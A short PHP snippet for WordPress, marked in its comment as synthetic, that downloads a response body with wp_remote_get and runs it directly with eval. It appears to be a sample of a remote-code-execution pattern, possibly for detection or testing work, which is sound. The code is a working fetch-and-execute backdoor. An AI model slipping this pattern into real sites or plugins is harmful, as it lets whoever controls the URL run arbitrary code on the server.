<?php
// SYNTHETIC: remote code via wp_remote_get then eval
$body = wp_remote_retrieve_body(wp_remote_get($url));
eval($body);
